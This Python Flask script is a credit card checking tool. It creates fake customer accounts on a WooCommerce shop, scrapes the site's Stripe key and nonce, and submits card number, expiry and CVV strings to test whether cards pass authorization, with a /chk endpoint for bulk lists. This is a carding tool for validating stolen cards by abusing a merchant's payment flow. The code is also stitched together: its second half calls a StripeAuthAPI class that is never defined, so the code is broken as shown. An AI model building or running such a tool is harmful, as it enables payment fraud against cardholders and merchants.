from flask import Flask, request, jsonify
import requests, re, json, random
from faker import Faker
from bs4 import BeautifulSoup

app = Flask(__name__)

fake = Faker()
domain = "https://www.epicalarc.com"

def generate_user():
    fname = fake.first_name().lower()
    lname = fake.last_name().lower()
    email = f"{fname}{lname}{random.randint(1000,9999)}@example.com"
    password = fake.password(length=10, special_chars=True)
    return fname, lname, email, password


def register_user(session):
    fname, lname, email, password = generate_user()

    res = session.get(f"{domain}/my-account/")
    soup = BeautifulSoup(res.text, "html.parser")

    nonce = soup.find("input", {"name": "woocommerce-register-nonce"})["value"]
    referer = soup.find("input", {"name": "_wp_http_referer"})["value"]

    data = {
        "email": email,
        "password": password,
        "register": "Register",
        "woocommerce-register-nonce": nonce,
        "_wp_http_referer": referer,
    }

    headers = {
        "origin": domain,
        "referer": f"{domain}/my-account/",
        "content-type": "application/x-www-form-urlencoded",
        "user-agent": fake.user_agent(),
    }

    session.post(f"{domain}/my-account/", headers=headers, data=data)


def get_stripe_key_and_nonce(session):
    res = session.get(f"{domain}/my-account/add-payment-method/")
    html = res.text

    stripe_pk = re.search(r'pk_(live|test)_[0-9a-zA-Z]+', html)
    nonce = re.search(r'"createAndConfirmSetupIntentNonce":"(.*?)"', html)

    if not stripe_pk or not nonce:
        return None, None

    return stripe_pk.group(0), nonce.group(1)


def create_payment_method(stripe_pk, card, exp_month, exp_year, cvv):
    headers = {
        "accept": "application/json",
        "content-type": "application/x-www-form-urlencoded",
        "origin": "https://js.stripe.com",
        "referer": "https://js.stripe.com/",
        "user-agent": fake.user_agent(),
    }

    data = {
        "type": "card",
        "card[number]": card,
        "card[cvc]": cvv,
        "card[exp_year]": exp_year[-2:],
        "card[exp_month]": exp_month,
        "billing_details[address][postal_code]": "10001",
        "billing_details[address][country]": "US",
        "payment_user_agent": "stripe.js",
        "key": stripe_pk,
    }

    r = requests.post(
        "https://api.stripe.com/v1/payment_methods",
        headers=headers,
        data=data
    )

    return r.json().get("id")


def confirm_setup(session, pm_id, nonce):

    headers = {
        "x-requested-with": "XMLHttpRequest",
        "origin": domain,
        "referer": f"{domain}/my-account/add-payment-method/",
        "content-type": "application/x-www-form-urlencoded; charset=UTF-8",
        "user-agent": fake.user_agent(),
    }

    data = {
        "action": "create_and_confirm_setup_intent",
        "wc-stripe-payment-method": pm_id,
        "wc-stripe-payment-type": "card",
        "_ajax_nonce": nonce,
    }

    res = session.post(
        f"{domain}/?wc-ajax=wc_stripe_create_and_confirm_setup_intent",
        headers=headers,
        data=data
    )

    return res.text


def start_checker(card_input):

    session = requests.Session()

    try:
        card, month, year, cvv = card_input.split("|")

        register_user(session)

        stripe_pk, nonce = get_stripe_key_and_nonce(session)

        if not stripe_pk:
            return {"status": "error", "message": "Failed to extract stripe key"}

        pm_id = create_payment_method(stripe_pk, card, month, year, cvv)

        if not pm_id:
            return {"status": "error", "message": "Failed to create payment method"}

        result = confirm_setup(session, pm_id, nonce)

        try:
            rjson = json.loads(result)

            if rjson.get("success") and rjson["data"].get("status") == "succeeded":
                return {
                    "status": "approved",
                    "setup_intent": rjson["data"].get("id"),
                    "message": "Stripe Auth Passed"
                }

            return rjson

        except:
            return {"status": "unknown", "response": result}

    except Exception as e:
        return {"status": "error", "message": str(e)}


# 
# Flask API Server
from flask import Flask, request, jsonify

app = Flask(__name__)

# Global instance (in production, use proper session management)
api = StripeAuthAPI()

@app.route('/chk', methods=['GET'])
def check_cards():
    """API endpoint to check cards"""
    lista = request.args.get('lista', '')
    
    if not lista:
        return jsonify({'error': 'No cards provided'}), 400
    
    # Split cards by newline
    cards = lista.strip().split('\n')
    
    results = []
    for card_str in cards:
        if card_str.strip():
            result = api.process_card(card_str.strip())
            results.append(result)
    
    return jsonify({'results': results})

@app.route('/health', methods=['GET'])
def health_check():
    """Health check endpoint"""
    return jsonify({'status': 'online', 'account_created': api.account_created})

if __name__ == '__main__':
    # Initialize the API
    print("Initializing Stripe Auth API...")
    print(f"Base URL: {api.base_url}")
    
    # Try to create account first
    print("Creating account...")
    if api.register_account():
        print("Account created successfully!")
    else:
        print("Account creation failed, will retry per request")
    
    # Start Flask server
    print("Starting API server on http://0.0.0.0:5000")
    app.run(host='0.0.0.0', port=5000, debug=False)
